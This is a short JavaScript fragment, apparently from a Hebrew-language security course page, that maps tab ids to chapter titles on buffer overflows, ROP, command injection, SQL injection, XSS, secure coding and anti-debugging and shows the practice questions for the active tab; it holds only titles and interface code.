'tab-rop': '2. תכנות מונחה-חזרה (ROP)',
'tab-cmd': '3. טיפול בקלט והחדרת פקודות',
'tab-sqli': '4. הזרקות SQL והחדרת קוד',
'tab-xss': '5. תסרוט חוצה-אתרים (XSS)',
'tab-secure-code': '6. כתיבת קוד בטוח, צוות חדירה וסביבה',
'tab-anti-debug': '7. הנדסה לאחור, Anti-Debug ושאלות הפרק'
};
const t = currentActiveTab || 'tab-bof';
showQuestions(t, titles[t] || 'שאלות תרגול ליחידה', evt);
}
